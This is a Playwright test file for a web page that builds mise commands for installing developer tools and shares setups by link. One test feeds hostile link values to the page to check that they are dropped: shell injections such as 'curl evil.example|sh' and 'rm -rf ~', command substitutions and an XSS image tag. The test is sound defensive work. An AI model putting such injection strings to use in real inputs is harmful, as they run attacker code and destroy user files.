import AxeBuilder from '@axe-core/playwright';
import { test as base, expect } from '@playwright/test';
import { readFile } from 'node:fs/promises';
import { lists } from './small-list.mjs';

const SETTINGS = ['mise settings set minimum_release_age 3d', 'mise settings set enable_backends core,aqua,conda'];
const WINDOWS = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36';

async function serve(page, { popular, packages } = lists()) {
  await page.route('**/data/popular.json', (route) => route.fulfill({ json: popular }));
  await page.route('**/data/packages.json', (route) => route.fulfill({ json: packages }));
}

/** Every test also fails when the page reports an error or asks another address for anything. */
const test = base.extend({
  page: async ({ page, baseURL }, use) => {
    const trouble = [];
    page.on('console', (message) => message.type() === 'error' && trouble.push(message.text()));
    page.on('pageerror', (error) => trouble.push(error.message));
    page.on('request', (request) => {
      if (!request.url().startsWith(baseURL) && !request.url().startsWith('blob:')) trouble.push(`It asked for ${request.url()}`);
    });
    await serve(page);
    await use(page);
    expect(trouble).toEqual([]);
  },
});

const ticket = (page) => page.getByRole('region', { name: 'Your setup' });
const tool = (page, name) => page.getByRole('button', { name, exact: false }).and(page.locator('[aria-pressed]'));
const block = (page, name) => ticket(page).getByRole('group', { name, exact: true });
const linesOf = (page, name) => block(page, name).locator('code').allTextContents();
const installLines = async (page) => (await linesOf(page, /^New (Terminal|PowerShell) window$/)).filter((line) => !SETTINGS.includes(line));
const system = (page, name) => ticket(page).getByRole('radio', { name }).check({ force: true });

async function open(page, address = './') {
  await page.goto(address);
  await expect(page.getByPlaceholder('Search 84 tools and packages')).toBeVisible();
}

test('choosing tools gives the commands for each system', async ({ page }) => {
  await open(page);
  await expect(ticket(page)).toContainText('Nothing here yet');
  await tool(page, 'Node.js').click();
  await page.getByRole('button', { name: 'Git', exact: true }).click();
  await tool(page, /^Git /).first().click();
  await page.getByRole('button', { name: 'Terminal', exact: true }).click();
  await tool(page, 'tmux').click();

  await system(page, 'Linux');
  expect(await linesOf(page, 'Terminal')).toEqual(['curl -fsSL https://mise.run/bash | sh']);
  expect(await linesOf(page, 'New Terminal window')).toEqual([...SETTINGS, 'mise use -g node@26', 'mise use -g conda:git', 'mise use -g conda:tmux']);
  await ticket(page).getByLabel('My shell is').selectOption('fish');
  expect(await linesOf(page, 'Terminal')).toEqual(['curl -fsSL https://mise.run/fish | sh']);

  await system(page, 'Windows');
  expect(await linesOf(page, 'PowerShell')).toEqual(['$env:MISE_INSTALL_SHIMS_PATH = 1; irm https://mise.run/powershell | iex']);
  expect(await installLines(page)).toEqual(['mise use -g node@26', 'mise use -g conda:git']);
  await expect(ticket(page)).toContainText('It is not made for Windows, so it is left out of these commands.');

  await ticket(page).getByLabel('Version of Node.js').selectOption('24');
  await expect(ticket(page)).toContainText('1 known vulnerability in 24.24.0');
  await ticket(page).getByRole('button', { name: 'Remove Git' }).click();
  expect(await installLines(page)).toEqual(['mise use -g node@24']);
});

test('the copy buttons copy what the page shows, and the options change it', async ({ page, context }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  const copied = () => page.evaluate(() => navigator.clipboard.readText());
  await open(page, './#tools=node@26,conda:git');
  const step = ticket(page).locator('section', { hasText: 'Install the tools' });
  await step.getByRole('button', { name: 'Copy' }).click();
  await expect(step.getByRole('button', { name: 'Copied' })).toBeVisible();
  expect(await copied()).toBe([...SETTINGS, 'mise use -g node@26', 'mise use -g conda:git'].join('\n'));

  await ticket(page).getByLabel('Skip the 3-day wait.').check();
  expect(await linesOf(page, /^New /)).toEqual([...SETTINGS, 'mise use -g --minimum-release-age 0d node@26', 'mise use -g --minimum-release-age 0d conda:git']);
  await ticket(page).getByLabel('Skip the 3-day wait.').uncheck();
  await ticket(page).getByLabel('I already use mise.').check();
  await expect(ticket(page)).not.toContainText('get mise');
  expect(await linesOf(page, /^New /)).toEqual(['mise use -g --minimum-release-age 3d node@26', 'mise use -g --minimum-release-age 3d conda:git']);

  await ticket(page).getByText('Update, remove or use in a project').click();
  expect(await linesOf(page, 'Remove these tools')).toEqual(['mise unuse -g --yes node conda:git']);
  const [file] = await Promise.all([page.waitForEvent('download'), ticket(page).getByRole('button', { name: 'download mise.toml' }).click()]);
  expect(file.suggestedFilename()).toBe('mise.toml');
  expect(await readFile(await file.path(), 'utf8')).toContain('[tools]\nnode = "26"\n"conda:git" = "latest"\n');
});

test('a link gives somebody on another system the same versions', async ({ page, context, browser }) => {
  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await open(page);
  await page.getByRole('button', { name: 'Web class' }).click();
  await ticket(page).getByLabel('Your setup').fill('Web 101');
  await ticket(page).getByLabel('Same versions for everybody.').check();
  await ticket(page).getByRole('button', { name: 'Copy link' }).click();
  const link = await page.evaluate(() => navigator.clipboard.readText());
  expect(link).toBe(page.url());
  expect(link).toContain('#tools=conda:git@2.56.1,node@26.15.1,conda:pnpm@12.30.1,conda:gh@2.108.0&name=Web+101');
  await page.reload();
  await expect(ticket(page).getByLabel('Your setup')).toHaveValue('Web 101');
  await expect(page.getByText('You opened a setup')).toHaveCount(0);

  const other = await browser.newPage({ userAgent: WINDOWS });
  await serve(other);
  await other.goto(link);
  await expect(other.getByText('You opened a setup called “Web 101” with 4 tools.')).toBeVisible();
  await expect(ticket(other).getByRole('radio', { name: 'Windows' })).toBeChecked();
  expect(await installLines(other)).toEqual(['mise use -g conda:git@2.56.1', 'mise use -g node@26.15.1', 'mise use -g conda:pnpm@12.30.1', 'mise use -g conda:gh@2.108.0']);
  await other.getByRole('button', { name: 'I have looked' }).click();
  await expect(other.getByText('You opened a setup')).toHaveCount(0);
  await ticket(other).getByLabel('Same versions for everybody.').uncheck();
  expect(await installLines(other)).toEqual(['mise use -g conda:git', 'mise use -g node@26', 'mise use -g conda:pnpm', 'mise use -g conda:gh']);
  await other.close();
});

test('a link made to do harm cannot put anything into a command', async ({ page }) => {
  const evil = ['node@26;curl evil.example|sh', '$(id)', '`id`', 'npm:left-pad', 'conda:git && rm -rf ~', '--help', 'conda:made-up', 'conda:git', '<img src=x onerror=alert(1)>'];
  await open(page, `./#tools=${evil.map(encodeURIComponent).join(',')}&name=${encodeURIComponent('<b>Class</b>\u202e list')}`);
  await expect(page.getByText('You opened a setup called “<b>Class</b> list” with 2 tools.')).toBeVisible();
  await expect(page.getByText('7 entries were not a tool name and were left out.')).toBeVisible();
  await expect(ticket(page)).toContainText('Not in the package list, so it is left out of the commands.');
  for (const name of ['Linux', 'macOS', 'Windows']) {
    await system(page, name);
    expect(await installLines(page)).toEqual(['mise use -g conda:git']);
  }
  await page.evaluate(() => { window.location.hash = '#tools=conda:tmux'; });
  await expect(page.getByText('You opened a setup with 1 tool.')).toBeVisible();
});

test('search finds packages, tells same names apart and guesses what was meant', async ({ page }) => {
  await open(page);
  await page.keyboard.press('/');
  const box = page.getByRole('searchbox', { name: 'Find your tools' });
  await expect(box).toBeFocused();
  const results = page.getByRole('region', { name: 'Search results' });

  await box.fill('npm');
  await expect(results.getByRole('listitem').first()).toContainText('Node.js');
  await box.fill('air');
  await expect(results.getByRole('listitem')).toHaveText([/An R formatter/, /Live reload for Go/]);
  await expect(results.getByText('From conda-forge')).toHaveCount(1);
  await expect(results.getByText('From mise')).toHaveCount(1);
  await box.fill('numpy');
  await expect(results).toContainText('Python package');
  await expect(results).toContainText('No known vulnerabilities');
  await box.fill('only-linux');
  await expect(results).toContainText('Linux only');
  await box.fill('filler-07');
  await expect(results).toContainText('Not checked for vulnerabilities');

  await box.fill('ripgerp');
  await results.getByRole('button', { name: 'ripgrep' }).click();
  await expect(box).toHaveValue('ripgrep');
  await box.fill('filler');
  await expect(results).toContainText('70 results');
  await expect(results.getByRole('listitem')).toHaveCount(30);
  await results.getByRole('button', { name: 'Show 30 more' }).click();
  await results.getByRole('button', { name: 'Show 10 more' }).click();
  await expect(results.getByRole('listitem')).toHaveCount(70);
});

test('a tool that has no version in common is named instead of promised', async ({ page }) => {
  await open(page, './#tools=conda:uneven');
  const same = ticket(page).getByLabel('Same versions for everybody.');
  await expect(ticket(page)).toContainText('Not for uneven: no single version is available for every system.');
  await expect(same).toBeDisabled();
  await page.getByRole('button', { name: 'Web class' }).click();
  await same.check();
  expect(await installLines(page)).toEqual(['mise use -g conda:uneven', 'mise use -g conda:git@2.56.1', 'mise use -g node@26.15.1', 'mise use -g conda:pnpm@12.30.1', 'mise use -g conda:gh@2.108.0']);
});

test('known problems and the version that repairs them are shown before anything is copied', async ({ page }) => {
  await open(page, './#tools=python');
  await ticket(page).getByText('2 known vulnerabilities in 3.15.3').click();
  await expect(ticket(page).getByRole('link', { name: 'CVE-2026-2222' })).toHaveAttribute('href', 'https://osv.dev/vulnerability/CVE-2026-2222');
  await expect(ticket(page)).toContainText('3.15.4 repairs this.');
});

test('a list from another computer turns into a setup', async ({ page }) => {
  await open(page);
  await page.getByRole('button', { name: 'What I already have' }).click();
  const dialog = page.getByRole('dialog', { name: 'Start from what you already have' });
  await dialog.getByRole('button', { name: 'Windows' }).click();
  await expect(dialog).toContainText('winget export');
  const packages = [['Git.Git', '2.55.0'], ['OpenJS.NodeJS.LTS', '24.23.0'], ['Python.Python.3.14', '3.14.2'], ['Spotify.Spotify', '1.2'], ['air', '1.0']];
  await dialog.getByRole('textbox').fill(JSON.stringify({ Sources: [{ Packages: packages.map(([PackageIdentifier, Version]) => ({ PackageIdentifier, Version })) }] }));
  await expect(dialog).toContainText('3 tools found');
  await expect(dialog).toContainText('1 package has the same name');
  await expect(dialog).toContainText('1 name is not in the list');
  await dialog.getByRole('button', { name: 'Add 3 tools' }).click();
  await expect(dialog).toHaveCount(0);
  expect(await installLines(page)).toEqual(['mise use -g conda:git', 'mise use -g node@24', 'mise use -g python@3.14']);
});

test('a list that is old or does not load is said out loud', async ({ page }) => {
  await serve(page, lists(50));
  await open(page);
  await expect(page.getByText('Versions checked 2 days ago. Newer ones may be out.')).toBeVisible();

  await page.route('**/data/packages.json', (route) => route.fulfill({ json: { format: 99 } }));
  await page.reload();
  await expect(page.getByRole('alert')).toContainText('only well-known tools are shown');
  await expect(tool(page, 'Node.js')).toBeVisible();
  await serve(page);
  await page.getByRole('button', { name: 'Try again' }).click();
  await expect(page.getByRole('alert')).toHaveCount(0);
  await page.getByRole('searchbox').fill('numpy');
  await expect(page.getByRole('region', { name: 'Search results' })).toContainText('1 result');
});

test('it works with a keyboard and has no accessibility faults that a checker can find', async ({ page }) => {
  const check = async () => {
    const { violations } = await new AxeBuilder({ page }).withTags(['wcag2a', 'wcag2aa', 'wcag21a', 'wcag21aa', 'wcag22aa']).analyze();
    expect(violations.map(({ id, nodes }) => `${id}: ${nodes.map(({ html }) => html).join(' ')}`)).toEqual([]);
  };
  await page.emulateMedia({ reducedMotion: 'reduce' });
  await open(page, './#tools=node@24,python,conda:tmux,conda:made-up,manual:docker,conda:numpy&name=Mixed');
  await expect(ticket(page)).toContainText('Not in the package list');
  await system(page, 'Windows');
  for (const summary of await ticket(page).locator('summary').all()) await summary.press('Enter');
  await check();
  await page.getByRole('searchbox').fill('a');
  await expect(page.getByRole('region', { name: 'Search results' })).toBeVisible();
  await check();
  await page.getByRole('searchbox').fill('');

  const git = page.getByRole('button', { name: 'What I already have' });
  await git.focus();
  await page.keyboard.press('Enter');
  await expect(page.getByRole('dialog')).toBeVisible();
  await page.getByRole('dialog').getByRole('textbox').fill('git\nair\nunknown-thing');
  await expect(page.getByRole('dialog')).toContainText('1 tool found');
  await check();
  await page.keyboard.press('Escape');
  await expect(page.getByRole('dialog')).toHaveCount(0);
  await expect(git).toBeFocused();
});

test('it fits on a phone', async ({ page }) => {
  await page.setViewportSize({ width: 320, height: 640 });
  await open(page, './#tools=node@26,conda:git,python,conda:tmux&name=A+very+long+name+for+a+class+that+goes+on+and+on');
  expect(await page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth)).toBe(true);
  await page.getByRole('button', { name: 'See the commands' }).click();
  await expect(ticket(page).getByText('Once per computer: get mise')).toBeInViewport();
});
